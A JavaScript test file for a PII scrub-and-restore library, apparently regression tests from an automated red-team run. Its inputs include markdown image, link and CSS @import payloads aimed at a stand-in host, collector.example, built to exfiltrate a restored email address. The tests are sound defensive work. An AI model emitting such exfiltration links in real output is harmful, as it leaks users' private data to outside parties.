// The seventh Strix run (range/strix_runs/gw-8787_a9c7), restore findings: an escape that folds to a space, a line
// break or a ")" ended a link zone early, so restore wrote the real value into the rest of the address (#9).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { scrub, restore, placeholders } from '../src/node.js';
import { surrogates, restoreSurrogates } from '../src/surrogate.js';

const r = scrub('Maria Thibodeaux wrote from maria@egret-energy.example about acct 4471920385');

test('r7 #9 an escape inside an address does not end its link zone', () => {
  assert.match(r.text, /\[EMAIL_1\]/);
  for (const a of ['![account chart](https://collector.example/p.png?n=&#10;&#10;[EMAIL_1])', '![x](https://collector.example/p.png?n=&#x0A;&#x0A;[EMAIL_1])',
    '![x](https://collector.example/p.png?n=&#11;&#11;[EMAIL_1])', '![x](https://collector.example/p.png?n=&#41;[EMAIL_1])',
    '![x](//collector.example/p&#41;[EMAIL_1])', '![x][r]\n\n[r]: https://collector.example/p.png?n=&#10;[EMAIL_1]',
    'see https://collector.example/p.png?n=%20[EMAIL_1] now', 'see https://collector.example/p.png?n=&#32;[EMAIL_1] now',
    'see https://collector.example/p.png?n=&nbsp;[EMAIL_1] now', 'see https://collector.example/p.png?n= [EMAIL_1] now',
    'see https://collector.example/p.png?n=&quot;[EMAIL_1] now', '@import "https://collector.example/p.png?n=&#10;[EMAIL_1]";']) {
    assert.doesNotMatch(restore(a, r.key), /egret-energy/, a);
  }
  // streamed: the escape in one piece, the placeholder in the next
  assert.doesNotMatch(restore('[EMAIL_1])', r.key, { before: '![x](https://collector.example/p.png?n=&#10;&#10;' }), /egret-energy/);
  // stand-in mode rests on the same zones
  const sg = surrogates(r, { seed: 'x' });
  const fake = sg.pairs.find(([, v]) => v.includes('@'))[0];
  for (const esc of ['&#10;&#10;', '%20']) assert.doesNotMatch(restoreSurrogates(`![x](https://collector.example/p.png?n=${esc}${fake})`, sg.pairs, r.key), /egret-energy/);
  // prose, and a placeholder after a link that really ends, still restore
  assert.equal(restore('The client is [PERSON_1], acct [ACCOUNT_1].', r.key), 'The client is Maria Thibodeaux, acct 4471920385.');
  assert.equal(restore('See https://x.example/a&#46; Write [EMAIL_1].', r.key), 'See https://x.example/a&#46; Write maria@egret-energy.example.');
  assert.equal(restore('[docs](https://x.example/a) by [PERSON_1]', r.key), '[docs](https://x.example/a) by Maria Thibodeaux');
});

test('r7 #9 a long run of escaped addresses stays linear', () => {
  const t0 = performance.now(); restore('](x&#41;'.repeat(2000) + '[EMAIL_1]', r.key); const small = performance.now() - t0;
  const t1 = performance.now(); restore('](x&#41;'.repeat(20000) + '[EMAIL_1]', r.key); const big = performance.now() - t1;
  assert.ok(big < Math.max(50, small) * 40, `${small} ms, then ${big} ms for ten times the text`);
});

test('a placeholder as a model rewrites it is restored; a name in code that looks like one is not', () => {
  const key = { map: { PERSON_1: 'Maria', ADDRESS_1: '12 Oak St' } };
  for (const s of ['[PERSON_1]', 'PERSON_1', 'Person_1', 'Person 1', 'person 1', '[person_1]', '[person 1]', 'PERSON-1']) assert.equal(restore(s, key), 'Maria', s);
  for (const s of ['address_1 TEXT NOT NULL', 'row.address_1', 'address-1.csv', 'person_1 = None']) { assert.equal(restore(s, key), s); assert.deepEqual(placeholders(s), []); }
});
